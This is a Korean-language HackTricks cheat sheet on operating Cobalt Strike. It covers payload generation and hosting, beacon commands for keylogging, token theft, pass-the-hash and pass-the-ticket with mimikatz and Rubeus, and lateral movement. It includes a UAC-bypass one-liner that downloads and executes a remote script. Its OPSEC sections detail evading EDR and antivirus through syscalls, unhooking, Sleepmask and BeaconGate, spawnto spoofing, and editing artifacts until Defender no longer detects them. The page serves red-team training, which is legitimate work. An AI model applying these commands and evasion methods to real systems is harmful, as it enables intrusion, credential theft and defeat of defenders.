# <span class="translation-source-anchor" id="cobalt-strike"></span>코발트 스트라이크

{{#include ../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="listeners"></span>리스너

### <span class="translation-source-anchor" id="c2-listeners"></span>C2 리스너

`Cobalt Strike -> Listeners -> Add/Edit` 그러면 수신 대기 위치, 사용할 비콘 종류(http, dns, smb...) 등을 선택할 수 있습니다.

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>피어 투 피어 리스너

이 리스너의 비콘은 C2와 직접 통신할 필요가 없으며, 다른 비콘을 통해 C2와 통신할 수 있습니다.

`Cobalt Strike -> Listeners -> Add/Edit` 그런 다음 TCP 또는 SMB 비콘을 선택해야 합니다.

* **TCP 비콘은 선택한 포트에서 리스너를 설정합니다.** 다른 비콘에서 TCP 비콘에 연결하려면 `connect <ip> <port>` 명령을 사용합니다.
* **SMB 비콘은 선택한 이름의 파이프 이름에서 수신 대기합니다.** SMB 비콘에 연결하려면 `link [target] [pipe]` 명령을 사용해야 합니다.

### <span class="translation-source-anchor" id="generate--host-payloads"></span>페이로드 생성 및 호스팅

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>파일로 페이로드 생성

`Attacks -> Packages ->`

* HTA 파일용 **`HTMLApplication`**
* 매크로가 포함된 Office 문서용 **`MS Office Macro`**
* .exe, .dll 또는 서비스 .exe용 **`Windows Executable`**
* **스테이징되지 않은** .exe, .dll 또는 서비스 .exe용 **`Windows Executable (S)`** (스테이징 방식보다 스테이징되지 않은 방식이 더 낫고 IoC가 적습니다.)

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>페이로드 생성 및 호스팅

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` 이 기능은 bitsadmin, exe, powershell, python 등의 형식으로 Cobalt Strike에서 비콘을 다운로드할 스크립트/실행 파일을 생성합니다.

#### <span class="translation-source-anchor" id="host-payloads"></span>페이로드 호스팅

웹 서버에서 호스팅할 파일이 이미 있다면 `Attacks -> Web Drive-by -> Host File`으로 이동하여 호스팅할 파일과 웹 서버 구성을 선택하세요.

### <span class="translation-source-anchor" id="beacon-options"></span>비콘 옵션

<details>
<summary>비콘 옵션 및 명령</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>사용자 지정 임플란트 / Linux 비콘

- 사용자 지정 에이전트는 등록/체크인을 하고 작업을 받기 위해 Cobalt Strike Team Server의 HTTP/S 프로토콜(기본 Malleable C2 프로필)과 통신하기만 하면 됩니다. 작업 전달 및 출력을 위해 Cobalt Strike UI를 재사용하려면 프로필에 정의된 것과 동일한 URI/헤더/메타데이터 암호화를 구현하세요.<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- Aggressor 스크립트(예: `CustomBeacon.cna`)를 사용하면 비 Windows 비컨의 페이로드 생성을 래핑하여, 운영자가 GUI에서 리스너를 선택하고 ELF 페이로드를 바로 생성할 수 있습니다.
- Team Server에 노출되는 Linux 작업 핸들러의 예: `sleep`, `cd`, `pwd`, `shell`(임의 명령 실행), `ls`, `upload`, `download`, `exit`. 이러한 핸들러는 Team Server가 예상하는 작업 ID에 매핑되며, 올바른 형식으로 출력을 반환하도록 서버 측에서 구현해야 합니다.
- Linux에서 BOF를 지원하려면 [TrustedSec의 ELFLoader](https://github.com/trustedsec/ELFLoader)(Outflank 스타일 BOF도 지원)를 사용해 Beacon Object Files를 프로세스 내에서 로드하면 됩니다. 이를 통해 새 프로세스를 생성하지 않고도 임플란트의 컨텍스트/권한으로 모듈식 사후 익스플로잇을 실행할 수 있습니다.<sup>[[2]](#references)[[3]](#references)</sup>
  별도의 BOF 태스킹 예시와 함께 Linux 로더 형식 및 프로세스 경계에 관한 주의 사항은 [Linux BOF 로더 형식 및 프로세스 경계](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries)를 참조하세요.
- 사용자 지정 비컨에 SOCKS 핸들러를 포함하면 Windows 비컨과 동일한 피벗 기능을 유지할 수 있습니다. 운영자가 `socks <port>`를 실행하면 임플란트가 로컬 프록시를 열어 운영자 도구의 트래픽을 침해된 Linux 호스트를 거쳐 내부 네트워크로 라우팅해야 합니다.

## <span class="translation-source-anchor" id="opsec"></span>작전 보안

### Execute-Assembly

**`execute-assembly`** 는 원격 프로세스 인젝션을 사용해 **희생 프로세스**에서 지정된 프로그램을 실행합니다. 프로세스 내부에 인젝션할 때 모든 EDR이 감시하는 특정 Windows API를 사용하므로 매우 눈에 띕니다. 하지만 같은 프로세스에서 무언가를 로드하는 데 사용할 수 있는 사용자 지정 도구도 있습니다.

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- Cobalt Strike에서는 BOF(Beacon Object Files)도 사용할 수 있습니다. [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

Aggressor 스크립트 `https://github.com/outflanknl/HelpColor`는 Cobalt Strike에 `helpx` 명령을 추가합니다. 이 명령은 BOF(녹색), Frok&Run(노란색) 등인지, ProcessExecution, 인젝션 등(빨간색)인지 명령에 색을 표시합니다. 이를 통해 어떤 명령이 더 은밀한지 파악할 수 있습니다.

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>최신 프로세스 내 사후 실행

최근 버전에는 기존 COFF BOF의 제약이 너무 클 때 사용할 수 있는 두 가지 대안이 추가되었습니다.

- **Beacon Interpreter**는 Team Server에서 C 코드를 중간 바이트코드로 컴파일한 다음 Beacon에 내장된 VM에서 실행합니다. 바이트코드는 네이티브 실행 코드가 아니라 데이터로 유지되므로, BOF를 로드할 때 일반적으로 필요한 추가 실행 메모리 할당과 RW에서 RX로의 권한 전환을 피할 수 있습니다. 스크립트는 Beacon API를 가져오고 BOF 스타일의 동적 함수 확인(DFR) 프로토타입을 선언할 수 있습니다.
- **BOF-PE**는 현재 Beacon에서 완전한 EXE 또는 DLL을 로드합니다. 이 형식은 Beacon API를 유지하면서 일반 PE 가져오기, 예외 처리, 더 풍부한 C++ 기능 및 외부 라이브러리를 지원합니다. 작은 COFF BOF보다 무겁기 때문에 추가 런타임이 유용한 경우에만 선택하세요.

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

이러한 메커니즘은 로더와 관련된 신호를 줄여 주지만, 스크립트의 동작이나 Windows API 호출에서 발생하는 텔레메트리까지 줄여 주지는 않습니다.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>사용자로 가장하기

다음과 같은 이벤트를 확인할 수 있습니다: `Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents`: 

- 보안 EID 4624 - 일반적인 근무 시간을 파악할 수 있도록 모든 대화형 로그온을 확인합니다.
- 시스템 EID 12, 13 - 종료/시작/절전 빈도를 확인합니다.
- Security EID 4624/4625 - 인바운드 NTLM 인증 시도가 유효한지/유효하지 않은지 확인합니다.
- Security EID 4648 - 이 이벤트는 일반 텍스트 자격 증명을 사용해 로그온할 때 생성됩니다. 프로세스가 이 이벤트를 생성했다면, 해당 바이너리의 구성 파일이나 코드 내부에 자격 증명이 일반 텍스트로 들어 있을 가능성이 있습니다.

Cobalt Strike에서 `jump`를 사용할 때는 새 프로세스가 더 정상적으로 보이도록 `wmi_msbuild` 메서드를 사용하는 것이 좋습니다.

### <span class="translation-source-anchor" id="use-computer-accounts"></span>컴퓨터 계정 사용

방어 담당자들은 일반적으로 사용자에게서 발생하는 이상 동작을 확인하고 **서비스 계정과 `*$`와 같은 컴퓨터 계정을 모니터링 대상에서 제외**합니다. 이러한 계정을 사용해 측면 이동이나 권한 상승을 수행할 수 있습니다.

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>스테이지리스 페이로드 사용

스테이지리스 페이로드는 C2 서버에서 두 번째 스테이지를 다운로드할 필요가 없으므로 스테이지 방식 페이로드보다 탐지하기 어렵습니다. 즉, 최초 연결 후에는 네트워크 트래픽을 생성하지 않아 네트워크 기반 방어에 탐지될 가능성이 낮습니다.

### <span class="translation-source-anchor" id="tokens--token-store"></span>토큰 및 토큰 저장소

토큰을 탈취하거나 생성할 때는 주의해야 합니다. EDR이 스레드 토큰을 열거해 프로세스 내부의 **다른 사용자에게 속한 토큰**이나 SYSTEM 토큰까지 탐지할 수 있기 때문입니다.

토큰을 **비콘별로** 저장할 수 있으므로 같은 토큰을 계속해서 다시 탈취할 필요가 없습니다. 측면 이동을 수행하거나 탈취한 토큰을 여러 번 사용해야 할 때 유용합니다:

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store 표시
- `token-store use <id>`
- `token-store remove <id>`
- 토큰 저장소 모두 제거

측면 이동 시에는 일반적으로 새 토큰을 생성하거나 해시 전달 공격을 수행하는 것보다 **토큰을 탈취하는 편이 낫습니다** .

### <span class="translation-source-anchor" id="guardrails"></span>가드레일

Cobalt Strike에는 **가드레일**이라는 기능이 있어 방어 담당자가 탐지할 수 있는 특정 명령이나 작업의 사용을 방지합니다. 가드레일은 측면 이동이나 권한 상승에 흔히 사용되는 `make_token`, `jump`, `remote-exec` 등의 특정 명령을 차단하도록 구성할 수 있습니다.

또한 저장소 [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks)에는 페이로드를 실행하기 전에 고려해 볼 만한 검사 항목과 아이디어도 포함되어 있습니다.

### <span class="translation-source-anchor" id="tickets-encryption"></span>티켓 암호화

AD에서는 티켓 암호화에 주의해야 합니다. 일부 도구는 기본적으로 Kerberos 티켓에 RC4 암호화를 사용하지만, 이는 AES 암호화보다 보안성이 낮으며 최신 환경에서는 기본적으로 AES를 사용합니다. 약한 암호화 알고리즘을 모니터링하는 방어 담당자는 이를 탐지할 수 있습니다.

### <span class="translation-source-anchor" id="avoid-defaults"></span>기본값 피하기

Cobalt Strike를 사용할 때 기본 SMB 파이프 이름은 `msagent_####` 및 `"status_####`입니다. 이 이름을 변경하세요. 다음 명령을 사용하면 Cobalt Strike에서 기존 파이프의 이름을 확인할 수 있습니다: `ls \\.\pipe\`

또한 SSH 세션에서는 `\\.\pipe\postex_ssh_####`라는 파이프가 생성됩니다. `set ssh_pipename "<new_name>";`로 이름을 변경하세요.

또한 postex 익스플로잇 공격에서는 `\\.\pipe\postex_####` 파이프를 `set pipename "<new_name>"`로 수정할 수 있습니다.

Cobalt Strike 프로필에서는 다음과 같은 항목도 수정할 수 있습니다:

- `rwx` 사용 피하기
- `process-inject {...}` 블록에서 프로세스 주입 동작 방식(사용할 API)
- `post-ex {…}` 블록에서 "포크 앤 런"이 작동하는 방식
- 대기 시간
- 메모리에 로드할 바이너리의 최대 크기
- `stage {...}` 블록을 사용한 메모리 사용량 및 DLL 콘텐츠
- 네트워크 트래픽

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask와 BeaconGate

Sleepmask는 Beacon과 추적 대상 힙 할당을 비활성 상태일 때 변환한 다음, 작업을 실행할 수 있도록 복원합니다. 현재 릴리스는 기본적으로 회피 기능을 제공하지만, 메모리 레이아웃, 할당 또는 호출 스택 요구 사항이 다를 때는 사용자 지정 Sleepmask BOF가 여전히 유용합니다. 4.13부터 기본 Sleepmask는 BeaconGate를 통해 프록시되는 API의 반환 주소도 스푸핑합니다.<sup>[[8]](#references)</sup>

**BeaconGate**는 이 설계를 `Sleep` 너머로 확장합니다. 선택된 WinAPI 호출을 `FUNCTION_CALL` 구조체로 나타내 Sleepmask BOF로 전달하며, 이 BOF는 호출을 실행하는 동안 Beacon을 마스킹할 수 있습니다. 프로필은 그룹(`Comms`, `Core`, `Cleanup` 또는 `All`) 전체에 게이트를 적용하거나 개별 API에만 적용할 수 있습니다:<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

`beacon_gate`에 나열된 API에는 게이트가 `syscall_method`보다 우선 적용됩니다. 나열되지 않은 API는 설정된 syscall 메서드를 계속 사용할 수 있습니다. `beacon_gate disable`과 `beacon_gate enable`로 런타임에 이 기능을 켜고 끌 수 있습니다. `All`을 무턱대고 활성화하지 마세요. `ps`와 같은 명령은 `OpenProcess`/`CloseHandle`을 반복적으로 호출하므로, 모든 호출에서 Beacon을 마스킹하고 마스킹 해제하면 CPU 사용량이 급증할 수 있습니다. Sleepmask-VS는 사용자 지정 게이트를 라이브 임플란트를 통해 반복적으로 테스트하지 않고 디버깅할 수 있도록 Beacon/Sleepmask 상태를 모의합니다.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>탐지되기 쉬운 프로세스 주입

프로세스에 코드를 주입하는 작업은 대개 매우 눈에 띕니다. 이는 **일반적인 프로세스는 보통 이런 작업을 수행하지 않으며, 이를 수행하는 방법도 매우 제한적이기 때문입니다**. 따라서 동작 기반 탐지 시스템에 탐지될 수 있습니다. 또한 EDR은 네트워크를 스캔하여 **디스크에 존재하지 않는 코드를 포함한 스레드**를 탐지할 수 있습니다(브라우저와 같은 프로세스는 JIT를 사용하므로 이런 스레드가 흔하긴 합니다). 예: [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | PID 및 PPID 관계

새 프로세스를 생성할 때는 탐지를 피하기 위해 프로세스 간의 **정상적인 부모-자식 관계를 유지하는 것**이 중요합니다. svchost.exe가 iexplorer.exe를 실행한다면 의심스러워 보일 것입니다. 일반적인 Windows 환경에서 svchost.exe는 iexplorer.exe의 부모 프로세스가 아니기 때문입니다.

Cobalt Strike에서 새 비콘을 생성하면 기본적으로 **`rundll32.exe`** 를 사용하는 프로세스가 만들어져 새 리스너를 실행합니다. 이는 은밀성이 낮고 EDR에 쉽게 탐지될 수 있습니다. 게다가 `rundll32.exe`는 인수 없이 실행되어 더욱 의심스럽습니다.

다음 Cobalt Strike 명령을 사용하면 새 비콘을 생성할 다른 프로세스를 지정하여 탐지를 어렵게 만들 수 있습니다:

```bash
spawnto x86 svchost.exe
```

프로필에서 이 설정 **`spawnto_x86` 및 `spawnto_x64`** 도 변경할 수 있습니다.

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>공격자 트래픽 프록시하기

공격자는 Linux 시스템에서도 도구를 로컬로 실행하고 피해자의 트래픽을 해당 도구로 전달해야 할 때가 있습니다(예: NTLM 릴레이).

또한 Pass-the-Hash 또는 Pass-the-Ticket 공격을 수행할 때, 피해자 시스템의 LSASS 프로세스를 수정하는 대신 공격자가 로컬에서 **자신의 LSASS 프로세스에 해시나 티켓을 추가**한 다음 이를 발판으로 이동하는 편이 더 은밀할 때도 있습니다.

하지만 백도어 프로세스에서 흔치 않은 트래픽(예: Kerberos)을 전송할 수 있으므로 **생성되는 트래픽에 주의해야** 합니다. 이를 위해 브라우저 프로세스로 이동할 수 있지만, 프로세스에 코드를 삽입하다가 탐지될 수도 있으니 은밀하게 수행할 방법을 고려하세요.


### <span class="translation-source-anchor" id="avoiding-avs"></span>백신 회피

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>AV/AMSI/ETW 우회

다음 페이지를 확인하세요:


{{#ref}}
av-bypass.md
{{#endref}}


#### <span class="translation-source-anchor" id="artifact-kit"></span>아티팩트 키트

일반적으로 `/opt/cobaltstrike/artifact-kit`에서 Cobalt Strike가 바이너리 비콘을 생성할 때 사용할 페이로드의 코드와 사전 컴파일된 템플릿(`/src-common`에 있음)을 찾을 수 있습니다.

생성된 백도어(또는 컴파일된 템플릿만)를 [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck)로 검사하면 Defender를 트리거하는 요소를 찾을 수 있습니다. 대개 문자열이 원인입니다. 따라서 최종 바이너리에 해당 문자열이 포함되지 않도록 백도어를 생성하는 코드를 수정하면 됩니다.

코드를 수정한 뒤 같은 디렉터리에서 `./build.sh`를 실행하고 `dist-pipe/` 폴더를 Windows 클라이언트의 `C:\Tools\cobaltstrike\ArtifactKit`에 복사합니다.

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

Cobalt Strike가 로드된 리소스가 아니라 원하는 디스크상의 리소스를 사용하도록 하려면 공격적인 스크립트 `dist-pipe\artifact.cna`를 로드해야 합니다.

#### <span class="translation-source-anchor" id="resource-kit"></span>리소스 키트

ResourceKit 폴더에는 PowerShell, VBA, HTA 등 Cobalt Strike의 스크립트 기반 페이로드 템플릿이 들어 있습니다.

템플릿을 [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck)로 검사하면 Defender(이 경우 AMSI)가 문제 삼는 부분을 찾아 수정할 수 있습니다:

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

탐지된 줄을 수정하면 탐지되지 않는 템플릿을 생성할 수 있습니다.

Cobalt Strike가 로드된 리소스가 아니라 원하는 디스크상의 리소스를 사용하도록 하려면 공격적인 스크립트 `ResourceKit\resources.cna`를 로드해야 합니다.

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>함수 후킹 | 시스템 호출

함수 후킹은 ERD가 악성 활동을 탐지할 때 사용하는 매우 일반적인 방법입니다. Cobalt Strike에서는 **시스템 호출**을 사용해 표준 Windows API 호출을 대체함으로써 이러한 후크를 우회할 수 있습니다. 이때 **`None`** 설정을 사용하거나, 함수의 `Nt*` 버전과 **`Direct`** 설정을 사용할 수 있습니다. 또는 Malleable 프로필에서 **`Indirect`** 옵션을 사용해 `Nt*` 함수를 건너뛸 수 있습니다. 시스템에 따라 한 옵션이 다른 옵션보다 더 은밀할 수 있습니다.

프로필에서 설정하거나 **`syscall-method`** 명령을 사용할 수 있습니다.

 하지만 이 방법은 소음이 발생할 수도 있습니다.

Cobalt Strike에서 함수 후크를 우회하기 위해 제공하는 한 가지 옵션은 다음 명령으로 해당 후크를 제거하는 것입니다: [**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof).

[**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) 또는 [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector)를 사용하면 어떤 함수에 후크가 설정되었는지 확인할 수도 있습니다.




<details>
<summary>기타 Cobalt Strike 명령</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Cobalt Strike Linux Beacon(커스텀 임플란트 PoC)](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [TrustedSec ELFLoader 및 Linux BOF](https://github.com/trustedsec/ELFLoader)
- [3] [Outflank nix BOF 템플릿](https://github.com/outflanknl/nix_bof_template)
- [4] [Cobalt Strike 메타데이터 암호화에 대한 Unit42 분석](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [Cobalt Strike 트래픽에 관한 SANS ISC 일기](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [SentinelOne CobaltStrikeParser](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13: 번역 과정에서 길을 잃다](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10: BeaconGate를 통과하며](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
